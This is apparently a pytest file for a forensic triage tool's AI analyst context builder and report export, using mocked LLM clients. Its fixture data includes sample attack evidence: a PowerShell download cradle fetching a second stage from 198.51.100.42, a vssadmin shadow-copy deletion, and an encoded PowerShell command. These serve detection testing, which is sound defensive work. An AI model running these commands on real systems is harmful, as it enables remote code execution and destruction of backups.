"""Isolated Phase 5A unit tests for AI Forensics Analyst context enrichment and backend report export.

Zero external network requests: all tests exercise pure context-building functions
or mock httpx.Client strictly in memory.
"""

from __future__ import annotations

import io
import json
import zipfile
from typing import Any, Dict, List

from backend.modules import ai_analyst
from backend.modules.ai_analyst import (
    analyze_triage_data,
    build_full_scan_context,
    sanitize_triage_payload,
)
from backend.modules.evidence_export import build_evidence_zip, build_html_report


def _sample_full_phase5a_context() -> Dict[str, Any]:
    return {
        "postureAudit": {
            "summary": {"total_checks": 12, "pass_count": 9, "fail_count": 2, "warn_count": 1},
            "overall_score": 68,
            "grade": "C",
            "checks": [
                {
                    "id": "POS-001",
                    "name": "Rogue Root CA Certificate",
                    "status": "fail",
                    "severity": "critical",
                    "category": "Certificates",
                    "detail": "Untrusted Root CA 'EvilCorp Intercept CA' installed in LocalMachine\\Root",
                    "mitre_techniques": ["T1553.004"],
                },
                {
                    "id": "POS-002",
                    "name": "PowerShell Script Block Logging",
                    "status": "fail",
                    "severity": "high",
                    "category": "Logging",
                    "detail": "EnableScriptBlockLogging is disabled",
                    "mitre_techniques": ["T1562.001"],
                },
                {
                    "id": "POS-003",
                    "name": "VSS Shadow Copy Protection",
                    "status": "warn",
                    "severity": "medium",
                    "category": "Ransomware Resilience",
                    "detail": "No recent Volume Shadow Copies found",
                },
                {
                    "id": "POS-004",
                    "name": "Windows Firewall Domain Profile",
                    "status": "pass",
                    "severity": "info",
                    "category": "Network",
                    "detail": "Enabled",
                },
            ],
        },
        "processTree": {
            "total_processes": 142,
            "root_count": 6,
            "suspicious_count": 1,
            "roots": [
                {
                    "pid": 1000,
                    "ppid": 4,
                    "name": "explorer.exe",
                    "cmdline": r"C:\Windows\explorer.exe",
                    "is_suspicious": False,
                    "children": [
                        {
                            "pid": 4820,
                            "ppid": 1000,
                            "name": "powershell.exe",
                            "cmdline": r"powershell.exe -enc SQBFAFgA -f C:\Users\analyst\AppData\Local\Temp\evil.exe",
                            "exe_path": r"C:\Users\analyst\AppData\Local\Temp\evil.exe",
                            "is_suspicious": True,
                            "severity": "high",
                            "suspicious_reasons": ["Encoded PowerShell spawned from Temp"],
                            "children": [],
                        }
                    ],
                }
            ],
        },
        "iocSweep": {
            "iocs_loaded": 250,
            "total_matches": 2,
            "source": "https://feeds.example.local/ioc-list.txt",
            "matches": [
                {
                    "severity": "low",
                    "ioc_type": "domain",
                    "ioc_value": "telemetry.low.example",
                    "source_module": "dns_cache",
                    "detail": "Low confidence domain hit",
                },
                {
                    "severity": "critical",
                    "ioc_type": "sha256",
                    "ioc_value": "deadbeef" * 8,
                    "source_module": "signature_check",
                    "detail": r"Matched running binary C:\Users\analyst\AppData\Local\Temp\evil.exe",
                },
            ],
        },
        "rmmRemnants": {
            "summary": {
                "total_detected": 2,
                "active_installed": 1,
                "remnant_uninstalled": 1,
            },
            "tools": [
                {
                    "tool_name": "AnyDesk",
                    "category": "rmm",
                    "status": "remnant_uninstalled",
                    "mitre_techniques": ["T1219"],
                    "evidence": r"Prefetch & AppData remnant at C:\Users\analyst\AppData\Roaming\AnyDesk\service.conf",
                },
                {
                    "tool_name": "cloudflared",
                    "category": "tunnel",
                    "status": "active_installed",
                    "mitre_techniques": ["T1572"],
                    "evidence": r"Running tunnel binary C:\Users\analyst\AppData\Local\Temp\evil.exe --tunnel",
                },
            ],
        },
        "sigmaDetections": {
            "summary": {
                "rules_loaded": 34,
                "records_evaluated": 1240,
                "total_detections": 2,
                "by_level": {"critical": 1, "high": 1, "medium": 0, "low": 0},
            },
            "attack_chain": {
                "detected": True,
                "chain_summary": "Execution -> Impact ransomware precursor chain observed",
                "stages_triggered": ["Execution", "Impact"],
            },
            "coverage": {
                "rules_blind_count": 4,
                "missing_sources": ["event_logs"],
                "blind_rules": ["Event Log Cleared (1102)", "New Service Installed (7045)"],
            },
            "detections": [
                {
                    "title": "Shadow Copy Deletion via vssadmin",
                    "level": "critical",
                    "source_module": "process_tree",
                    "mitre_techniques": ["T1490"],
                    "evidence": r"vssadmin delete shadows /all /quiet from C:\Users\analyst\AppData\Local\Temp\evil.exe",
                },
                {
                    "title": "Encoded PowerShell Download Cradle",
                    "level": "high",
                    "source_module": "psreadline",
                    "mitre_techniques": ["T1059.001"],
                    "evidence": "powershell.exe -EncodedCommand ...",
                    "decoded_payload": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')",
                },
            ],
        },
    }


def test_full_phase5a_context_includes_all_5_modules_attack_chain_blind_spots_and_decoded_payload():
    ctx_data = _sample_full_phase5a_context()

    # 1. Full-scan text context
    text = build_full_scan_context(ctx_data)
    assert "[POSTURE AUDIT]" in text
    assert "Rogue Root CA Certificate" in text
    assert "PowerShell Script Block Logging" in text
    assert "Windows Firewall Domain Profile" not in text  # passed check omitted

    assert "[PROCESS TREE]" in text
    assert "total_processes=142" in text
    assert "powershell.exe (PID 4820, PPID 1000)" in text

    assert "[CUSTOM IOC SWEEP]" in text
    assert "iocs_loaded=250" in text
    assert "https://feeds.example.local/ioc-list.txt" in text
    assert "deadbeef" in text

    assert "[RMM & TUNNEL REMNANTS]" in text
    assert "active_installed=1" in text
    assert "remnant_uninstalled=1" in text
    assert "AnyDesk" in text
    assert "cloudflared" in text
    assert "T1219" in text
    assert "T1572" in text

    assert "[SIGMA-LITE DETECTIONS]" in text
    assert "rules_loaded=34" in text
    assert "Execution -> Impact" in text
    assert "rules_blind_count=4" in text
    assert "event_logs" in text
    assert "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')" in text

    # 2. Sanitized dict context (used by chat & non-full-scan analyze)
    sanitized = sanitize_triage_payload(ctx_data)
    for key in ("posture_audit", "process_tree", "ioc_sweep", "rmm_remnants", "sigma_detections"):
        assert key in sanitized
    assert sanitized["sigma_detections"]["attack_chain"]["detected"] is True
    assert sanitized["sigma_detections"]["coverage"]["rules_blind_count"] == 4
    assert "DownloadString" in sanitized["sigma_detections"]["detections"][1]["decoded_payload"]


def test_phase5a_context_masks_windows_username_paths_with_redacted():
    ctx_data = _sample_full_phase5a_context()

    text = build_full_scan_context(ctx_data)
    assert "analyst" not in text
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\evil.exe" in text
    assert r"C:\Users\<REDACTED>\AppData\Roaming\AnyDesk\service.conf" in text

    sanitized_json = json.dumps(sanitize_triage_payload(ctx_data))
    assert "analyst" not in sanitized_json
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\evil.exe" in sanitized_json


def test_phase5a_sigma_token_cap_limits_to_15_and_prioritizes_critical_high():
    synthetic_detections: List[Dict[str, Any]] = []
    # Add 70 low, 20 medium, 6 high, 4 critical (100 total, intentionally unsorted)
    for i in range(70):
        synthetic_detections.append(
            {
                "title": f"Low Noise Rule {i}",
                "level": "low",
                "source_module": "anomaly_scan",
                "mitre_techniques": ["T1082"],
                "evidence": f"low_ev_{i}",
            }
        )
    for i in range(20):
        synthetic_detections.append(
            {
                "title": f"Medium Alert Rule {i}",
                "level": "medium",
                "source_module": "network_monitor",
                "mitre_techniques": ["T1071"],
                "evidence": f"med_ev_{i}",
            }
        )
    for i in range(6):
        synthetic_detections.append(
            {
                "title": f"High Threat Rule {i}",
                "level": "high",
                "source_module": "event_logs",
                "mitre_techniques": ["T1059.001"],
                "evidence": f"high_ev_{i}",
                "decoded_payload": "A" * 500,  # Must be truncated to <= 300 chars
            }
        )
    for i in range(4):
        synthetic_detections.append(
            {
                "title": f"Critical Compromise Rule {i}",
                "level": "critical",
                "source_module": "event_logs",
                "mitre_techniques": ["T1070.001"],
                "evidence": f"crit_ev_{i}",
            }
        )

    payload = {
        "sigmaDetections": {
            "summary": {"rules_loaded": 100, "records_evaluated": 5000, "total_detections": 100},
            "detections": synthetic_detections,
        }
    }

    sanitized = sanitize_triage_payload(payload)
    dets = sanitized["sigma_detections"]["detections"]
    assert len(dets) == 15

    # First 4 must be critical, next 6 must be high, remaining 5 must be medium (0 low)
    levels = [d["level"] for d in dets]
    assert levels[:4] == ["critical"] * 4
    assert levels[4:10] == ["high"] * 6
    assert levels[10:15] == ["medium"] * 5
    assert "low" not in levels

    # Decoded payload must be capped at 300 chars
    assert len(dets[4]["decoded_payload"]) <= 300

    # Full-scan text must also reflect capped 15/100 and exclude low noise rules
    text = build_full_scan_context(payload)
    assert "Detections (showing 15/100):" in text
    assert "Critical Compromise Rule 0" in text
    assert "High Threat Rule 0" in text
    assert "Low Noise Rule 0" not in text


def test_phase5a_backward_compatibility_empty_and_legacy_contexts():
    # 1. Empty dict
    empty_sanitized = sanitize_triage_payload({})
    assert empty_sanitized == {}

    empty_text = build_full_scan_context({})
    for header in (
        "[POSTURE AUDIT]",
        "[PROCESS TREE]",
        "[CUSTOM IOC SWEEP]",
        "[RMM & TUNNEL REMNANTS]",
        "[SIGMA-LITE DETECTIONS]",
    ):
        assert header not in empty_text

    # 2. Legacy 5-module payload without any Phase 1-4 keys
    legacy_payload = {
        "system_info": {
            "os_info": {"hostname": "LEGACY-HOST", "name": "Windows 11"},
            "security_status": {"is_admin": False, "defender_status": "Active"},
        },
        "anomaly_scan": {
            "total_processes_inspected": 40,
            "high_risk_count": 0,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [],
            "persistence_entries": [],
        },
    }
    legacy_sanitized = sanitize_triage_payload(legacy_payload)
    assert "system_info" in legacy_sanitized
    assert "anomaly_scan" in legacy_sanitized
    for new_key in ("posture_audit", "process_tree", "ioc_sweep", "rmm_remnants", "sigma_detections"):
        assert new_key not in legacy_sanitized

    legacy_text = build_full_scan_context(legacy_payload)
    assert "LEGACY-HOST" in legacy_text
    for header in (
        "[POSTURE AUDIT]",
        "[PROCESS TREE]",
        "[CUSTOM IOC SWEEP]",
        "[RMM & TUNNEL REMNANTS]",
        "[SIGMA-LITE DETECTIONS]",
    ):
        assert header not in legacy_text


def test_phase5a_snake_case_and_camel_case_keys_produce_identical_context():
    camel_ctx = _sample_full_phase5a_context()
    snake_ctx = {
        "posture_audit": camel_ctx["postureAudit"],
        "process_tree": camel_ctx["processTree"],
        "ioc_sweep": camel_ctx["iocSweep"],
        "rmm_remnants": camel_ctx["rmmRemnants"],
        "sigma_detections": camel_ctx["sigmaDetections"],
    }

    assert sanitize_triage_payload(snake_ctx) == sanitize_triage_payload(camel_ctx)
    assert build_full_scan_context(snake_ctx) == build_full_scan_context(camel_ctx)


def test_phase5a_provider_independent_delivery_to_gemini_openai_claude(monkeypatch):
    captured_prompts: Dict[str, str] = {}

    class _DummyResp:
        def __init__(self, payload: Dict[str, Any]) -> None:
            self.status_code = 200
            self._payload = payload
            self.text = json.dumps(payload)

        def json(self) -> Dict[str, Any]:
            return self._payload

    llm_body = json.dumps(
        {
            "risk_score": 82,
            "risk_level": "High",
            "executive_summary": "Correlated Sigma-Lite and RMM findings.",
            "key_findings": [],
            "remediation_steps": [],
        }
    )

    class _FakeClient:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def post(self, url, *args, **kwargs):
            body = kwargs.get("json") or {}
            if "generativelanguage.googleapis.com" in url:
                captured_prompts["gemini"] = body["contents"][0]["parts"][0]["text"]
                return _DummyResp({"candidates": [{"content": {"parts": [{"text": llm_body}]}}]})
            if "api.openai.com" in url:
                captured_prompts["openai"] = body["messages"][-1]["content"]
                return _DummyResp({"choices": [{"message": {"content": llm_body}}]})
            if "api.anthropic.com" in url:
                captured_prompts["claude"] = body["messages"][-1]["content"]
                return _DummyResp({"content": [{"type": "text", "text": llm_body}]})
            raise AssertionError(f"Unexpected URL: {url}")

    monkeypatch.setattr(ai_analyst.httpx, "Client", _FakeClient)
    monkeypatch.setattr(
        ai_analyst,
        "_run_deterministic_kev_audit",
        lambda: {"status": "offline", "matches": [], "total_matched_products": 0, "exploited_count": 0},
    )

    bundle = _sample_full_phase5a_context()
    for provider in ("gemini", "openai", "claude"):
        resp = analyze_triage_data(
            provider=provider,
            api_key="test-key",
            model=None,
            triage_payload={},
            autonomous_mode=False,
            full_scan_bundle=bundle,
        )
        assert resp.risk_score == 82
        prompt = captured_prompts[provider]
        assert "[POSTURE AUDIT]" in prompt
        assert "[SIGMA-LITE DETECTIONS]" in prompt
        assert "Execution -> Impact" in prompt
        assert "analyst" not in prompt
        assert "<REDACTED>" in prompt


def test_backend_report_and_evidence_zip_include_phase5a_modules_masked(monkeypatch):
    # Prevent fallback host collection during isolated unit test
    monkeypatch.setattr("backend.modules.evidence_export._collect_usb_devices_fallback", lambda: None)
    monkeypatch.setattr("backend.modules.evidence_export._collect_super_timeline_fallback", lambda: None)

    ctx_data = _sample_full_phase5a_context()
    payload = {
        "system_info": {"os_info": {"hostname": "TRIAGE-5A", "name": "Windows 11"}},
        "mask_paths": True,
        **ctx_data,
    }

    html_bytes, html_name = build_html_report(payload)
    assert html_name == "DFIR_Executive_Report.html"
    html_text = html_bytes.decode("utf-8")
    assert "Rogue Root CA Certificate" in html_text
    assert "Shadow Copy Deletion via vssadmin" in html_text
    assert "AnyDesk" in html_text
    assert "analyst" not in html_text
    assert "&lt;REDACTED&gt;" in html_text or "<REDACTED>" in html_text

    zip_bytes, _ = build_evidence_zip(payload)
    with zipfile.ZipFile(io.BytesIO(zip_bytes), "r") as zf:
        names = set(zf.namelist())
        for expected in (
            "09_posture_audit.json",
            "10_process_tree.json",
            "11_ioc_sweep.json",
            "12_rmm_remnants.json",
            "13_sigma_detections.json",
        ):
            assert expected in names
            content = zf.read(expected).decode("utf-8")
            assert "analyst" not in content
